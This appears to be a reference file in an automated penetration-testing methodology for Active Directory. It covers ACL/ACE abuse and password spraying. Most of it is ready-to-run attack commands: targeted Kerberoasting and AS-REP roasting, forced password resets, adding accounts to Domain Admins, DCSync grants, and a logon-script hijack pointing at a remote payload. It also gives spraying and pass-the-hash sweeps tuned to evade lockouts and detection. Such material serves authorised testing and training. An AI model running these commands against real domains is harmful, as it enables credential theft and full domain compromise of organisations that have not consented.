# AD Credential Access — ACL/ACE Abuse & Password Spraying

## ACL/ACE abuse for credential control

Enumerate promising ACEs with BloodHound first (`references/recon-bloodhound.md`); the abuses below are the
follow-through — `dacledit.py`/`bloodyAD` cross-platform, PowerView on Windows.

**GenericAll / GenericWrite / WriteProperty on a user or computer**:
- Set an SPN and Kerberoast the account (targeted Kerberoasting):
  ```bash
  bloodyAD --host 10.10.10.10 -d attack.lab -u john.doe -p 'Password123*' \
    set object <UserName> serviceprincipalname -v 'ops/whatever1'
  GetUserSPNs.py -dc-ip 10.10.10.10 attack.lab/john.doe:Password123* -request-user <UserName>
  ```
- Force `DONT_REQ_PREAUTH` *on* to make the account
  AS-REP roastable, grab the hash, then revert:
  ```bash
  bloodyAD --host [DC] -d [DOMAIN] -u attacker -p pass add uac target_user -f DONT_REQ_PREAUTH
  GetNPUsers.py DOMAIN/target_user -format hashcat -outputfile asrep.txt
  bloodyAD --host [DC] -d [DOMAIN] -u attacker -p pass remove uac target_user -f DONT_REQ_PREAUTH
  ```
- Overwrite the logon script attribute (`scriptPath`/`msTSInitialProgram`)
  to run attacker code the next time the victim logs on:
  ```bash
  bloodyAD --host 10.0.0.5 -d example.lab -u attacker -p 'Password123*' \
    set object delegate scriptpath -v '\\10.0.0.5\payload.bat'
  ```

**ForceChangePassword / User-Force-Change-Password / AllExtendedRights on
a user** — reset the target's password without knowing the old one:
```bash
bloodyAD --host [DC] -d DOMAIN -u attacker -p :<NThash> set password john.doe 'Password123!'
rpcclient -U 'attacker%pass' -W DOMAIN -c "setuserinfo2 target_user 23 target_newpwd"
```

**AddMember / Self / Self-Membership on a group** — add a controlled
principal directly into a privileged group (e.g. Domain Admins):
```bash
bloodyAD --host 10.10.10.10 -d example.lab -u hacker -p MyPassword123 add groupMember 'Domain Admins' hacker
```

**WriteAccountRestrictions (`User-Account-Restrictions` property set) on a computer** —
**Assumption:** an account allowed to join computers can only create them. A domain-join
delegation may grant this property set, and when it is inherited from the domain root or
a high OU it reaches existing computers. It writes `userAccountControl` and
`msDS-AllowedToActOnBehalfOfOtherIdentity`: RBCD on any of them. Paired with ForceChangePassword on
the computer, a **disabled** machine (a retired Exchange server or DC) can be re-enabled, given a
password and logged on as. **Signal:** BloodHound `WriteAccountRestrictions` edges and whether each is
inherited; BloodHound may not collect ForceChangePassword on computers, so read the DACL:
```bash
dacledit.py -action read -principal <JOIN_ACCOUNT> -target '<COMPUTER>$' <DOMAIN>/<USER>:<PASS>
```
**Proof:** the RBCD write accepted (`state-change`, revert it). Re-enabling an account is a
`state-change`; resetting a machine password is `destructive`: it breaks a live host's trust with
the domain and can disable a DC, so report the path, do not walk it. **Not it:** the right to
create computers alone, or a write on one you created.

**WriteOwner on any object** — take ownership, then grant yourself
whatever ACE you need next (chains directly into WriteDACL below):
```bash
bloodyAD --host my.dc.corp -d corp -u devil_user1 -p 'P@ssword123' set owner target_object devil_user1
owneredit.py -action write -new-owner attacker -target victim DOMAIN/user:pass
```

**WriteDACL on a domain object or a group** — grant DCSync rights
directly (`DS-Replication-Get-Changes` + `-All`), or full control:
```bash
# Grant DCSync
bloodyAD --host [DC] -d DOMAIN -u attacker -p :<NThash> add dcsync user2
dacledit.py -action write -rights DCSync -principal controlled_object -target target_object DOMAIN/user:pass

# Grant full control on a group
bloodyAD --host my.dc.corp -d corp -u devil_user1 -p 'P@ssword123' add genericAll 'cn=GROUP,dc=corp' devil_user1
```
`GenericAll` implies `AllExtendedRights`, which implies the two DCSync
rights — full control and explicit DCSync-grant achieve the same end.

**ReadLAPSPassword** (`GenericAll`/`AllExtendedRights` on the computer, or
`GetChanges`+`GetChangesInFilteredSet`/`GetChangesAll` for domain-wide LAPS
sync) and **ReadGMSAPassword** (listed principal in
`msDS-GroupMSAMembership`, or direct read on `msDS-ManagedPassword`) — see
`references/credential-access.md` § "Managed/computer account credential exposure" for the
extraction commands.

**Organizational Unit ACLs** — `GenericAll`/`WriteDACL` on an OU with
inheritance flags set compromises every non-`adminCount=1` child object
underneath it:
```bash
dacledit.py -action write -rights FullControl -inheritance -principal username \
  -target-dn 'OU=SERVERS,DC=lab,DC=local' lab.local/username:Password1
```
`GenericWrite`/"Manage Group Policy Links" on an OU additionally enables
**gPLink spoofing** (OUned, `tool_request` id `ouned`; details
`skill_ref('ad-methodology', 'gpo-abuse')` §3; port booking:
`skill_ref('ad-methodology', 'relay-lateral-movement')` § Listener Ports) — point
`gPLink` at a fake GPC on an LDAP server you run (DNS A record and a machine
account with an `ldap/<machine>.<domain>.<tld>` SPN), serve the GPT from an SMB
share, and get arbitrary scheduled-task execution on the OU's objects regardless
of `adminCount` (computer policy runs as SYSTEM; user policy runs as that user on
the machine where they log on).

**RODC object control** — administrative rights over a Read-Only DC
computer object let you add a Domain Admin to `msDS-RevealOnDemandGroup`
(and clear them from `msDS-NeverRevealGroup`), then dump the RODC's own
`krbtgt_XXXXX` key for a scoped golden ticket / key-list attack that
recovers the target admin's real password hash — see `references/persistence-tickets.md` for the
forged-ticket half of this chain.

## Password spraying

Spray a small set of high-probability passwords across many usernames
to stay under per-account lockout thresholds.
**RID 500 (built-in Administrator) can't be locked out** — useful as a
low-risk spray target, but also means a slow/undetected spray against it
specifically won't show up as lockouts.

Common candidates: seasonal/year patterns (`Summer2024!`), org-name-based
(`$CompanyName1`), generic weak defaults (`Welcome1`, `Password123`), and
blank passwords (NT hash `31d6cfe0d16ae931b73c59d7e0c089c0`).

```bash
# netexec — single password, many users
nxc smb targets.txt -u users.txt -p 'Summer2024!' -d domain.local --no-bruteforce --continue-on-success
nxc ldap targets.txt -u users.txt -p 'Summer2024!' -d domain.local
nxc rdp/winrm/mssql/wmi targets.txt -u users.txt -p 'Summer2024!' -d domain.local

# Kerberos pre-auth spraying — failures land in 4771, not the usual 4625 logon-failure event,
# and pre-auth failures don't always increment lockout counters the same way interactive logon does
kerbrute passwordspray -d domain.local --dc 10.10.10.10 users.txt 'Summer2024!' --delay 100
```

Check exposure before and after via `badPwdCount` (0 = unknown/never
tried) to gauge how close accounts already are to lockout:
```bash
netexec ldap 10.0.2.11 -u username -p password --kdcHost 10.0.2.11 --users
```

Lockout-aware tooling (smartbrute, sprayhound) pulls the domain's actual
lockout policy first and only sprays accounts with attempts to spare —
prefer these over a flat spray whenever valid low-privileged creds are
available to query the policy with. `DomainPasswordSpray` and
`Invoke-SMBAutoBrute` (PowerShell) support an explicit
`-LockoutThreshold`/attempt-budget parameter.

### Recovered passwords across accounts

Try each recovered password once against every enabled user with an attempt to spare (list from
LDAP). Read the lockout policy and each account's `badPwdCount` first:

```bash
nxc smb <DC> -u users.txt -p "$P" -d domain.local --continue-on-success    # P: the recovered password, read from its evidence file
```

Each recovered password is one attempt against every account it is tried on. Under a lockout threshold above
zero (zero is no lockout), leave out an account whose `badPwdCount` plus the attempts of this sweep would reach
it, and space the passwords by the policy's observation window when there are several. A hit is a credential of
the account it opens (`record_cred` with that `username`), and a dead end that rests on one account refusing a
password says nothing of the others.

The same sweep runs pass-the-hash with a recovered NT hash (`-H` in place of
`-p`); role-separated accounts (a developer and an approver, an admin and its
day-to-day user) are the usual hit:

```bash
nxc smb <DC> -u users.txt -H "$NTHASH" -d domain.local --continue-on-success
```


## Next steps

- What a new credential unlocks (ACEs/memberships), high-value ACL targets → `references/recon-bloodhound.md`
- Ticket forging → `references/persistence-tickets.md`; delegation abuse beyond the primitives here → `references/kerberos-delegation.md`
- Certificate-based credential theft (overlaps Shadow Credentials/PKINIT) → `skill_ref('adcs-methodology', 'adcs-shadow-credentials')`
- Relaying captured NetNTLM instead of cracking → `references/relay-ntlm.md`; lateral movement → `references/relay-host-to-host.md`
- Pivoting a compromised credential across a trust → `references/trusts.md`
- Credential-leaking deployment tooling (SCCM/MDT) → `skill_ref('sccm-methodology', 'sccm-overview')`; passwords in GPOs → `references/credential-access-attributes.md` § Group Policy Preferences (GPP) passwords
- Credentials stored inside a SQL Server (credential objects, Agent proxies, link logins) → `skill_ref('internal-methodology', 'databases-mssql')` (MSSQL, Stored credentials)
- Turning a stolen credential/hash/key into durable access → `references/persistence*.md`
